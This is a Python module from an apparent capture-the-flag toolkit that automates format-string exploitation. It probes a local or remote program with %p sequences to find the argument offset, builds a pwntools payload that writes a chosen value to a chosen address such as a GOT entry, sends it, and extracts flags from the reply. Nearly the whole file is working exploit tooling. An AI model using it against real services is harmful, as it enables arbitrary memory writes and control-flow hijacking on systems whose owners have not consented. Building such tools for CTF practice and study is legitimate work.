"""Format-string autopwn: find the arg offset and build a write payload.

`ctfkit fmt <bin>` sends a probe to find which `%N$p` slot holds your input
(the format-string offset), and with `--write ADDR=VALUE` builds a
`fmtstr_payload` that writes VALUE at ADDR (e.g. hijack a GOT entry). Needs
pwntools to run/build; without it, prints the manual recipe.
"""
import re

from .ui import C, bad, good, hdr, info, warn

_MARKER32 = 0x41414141
_MARKER64 = 0x4141414141414141


def parse_probe(output, hexes=None):
    """Find the 1-based %p slot whose value is our 'AAAA(AAAA)' marker.

    Returns the offset, or None. `output` is the program's response to a probe
    like  AAAAAAAA|%p|%p|...  .
    """
    vals = hexes if hexes is not None else re.findall(r"0x[0-9a-fA-F]+", output)
    for i, h in enumerate(vals, start=1):
        try:
            v = int(h, 16)
        except ValueError:
            continue
        if v in (_MARKER32, _MARKER64) or (v & 0xFFFFFFFF) == _MARKER32:
            return i
    return None


def parse_write_spec(spec):
    """'0x404018=0xdeadbeef' -> (0x404018, 0xdeadbeef)."""
    addr, sep, val = spec.partition("=")
    if not sep:
        raise ValueError("write spec must be ADDR=VALUE (hex)")
    return int(addr, 16), int(val, 16)


def _load_pwn():
    try:
        from pwn import context, fmtstr_payload, process
        from pwn import remote as pwn_remote
        return context, fmtstr_payload, process, pwn_remote
    except Exception:
        return None


def _probe_offset(process_factory, after=None):
    probe = b"AAAAAAAA|" + b"%p|" * 30
    io = process_factory()
    try:
        if after:
            io.sendlineafter(after.encode("latin-1"), probe)
        else:
            io.sendline(probe)
        data = io.recvall(timeout=2)
    finally:
        try:
            io.close()
        except Exception:
            pass
    return parse_probe(data.decode("latin-1", "replace"))


def cmd_fmt(path, offset=None, write=None, remote=None, after=None):
    hdr("format-string")
    pwn = _load_pwn()
    if pwn is None:
        warn("pwntools needed for fmt (pip install pwntools)")
        info("manual recipe:")
        print("  1) find offset: send  b'AAAAAAAA|' + b'%p|'*30, look for 0x4141...")
        print("  2) write:  payload = fmtstr_payload(OFFSET, {ADDR: VALUE})")
        return
    context, fmtstr_payload, process, pwn_remote = pwn
    context.log_level = "error"

    def factory():
        return pwn_remote(*_split_remote(remote)) if remote else process([path])

    if offset is None:
        if remote:
            warn("auto-offset probes a local process; pass --offset for remote")
        info("probing for the format-string offset ...")
        try:
            offset = _probe_offset(factory, after=after)
        except Exception as e:
            bad(f"probe failed: {e}")
            return
        if offset is None:
            bad("could not find the offset — is the input reflected via printf?")
            return
        good(f"format-string offset = {offset}")

    if not write:
        info(f"use it:  payload = fmtstr_payload({offset}, {{ADDR: VALUE}})")
        info("e.g. overwrite a GOT entry:  ctfkit fmt " + path
             + f" --offset {offset} --write 0x<got>=0x<target>")
        return

    try:
        addr, val = parse_write_spec(write)
    except ValueError as e:
        bad(str(e))
        return
    payload = fmtstr_payload(offset, {addr: val})
    good(f"payload writes {hex(val)} -> {hex(addr)} (offset {offset}, {len(payload)} bytes)")
    print(f"  {C.CY}{payload!r}{C.RST}")
    try:
        io = factory()
        if after:
            io.sendlineafter(after.encode("latin-1"), payload)
        else:
            io.sendline(payload)
        out = io.recvall(timeout=2)
        io.close()
        from .misc import find_flags
        for fl in find_flags(out):
            good(f"FLAG: {fl}")
    except Exception as e:
        warn(f"sent payload; I/O ended ({e})")


def _split_remote(remote):
    host, _, port = remote.rpartition(":")
    return host, int(port)
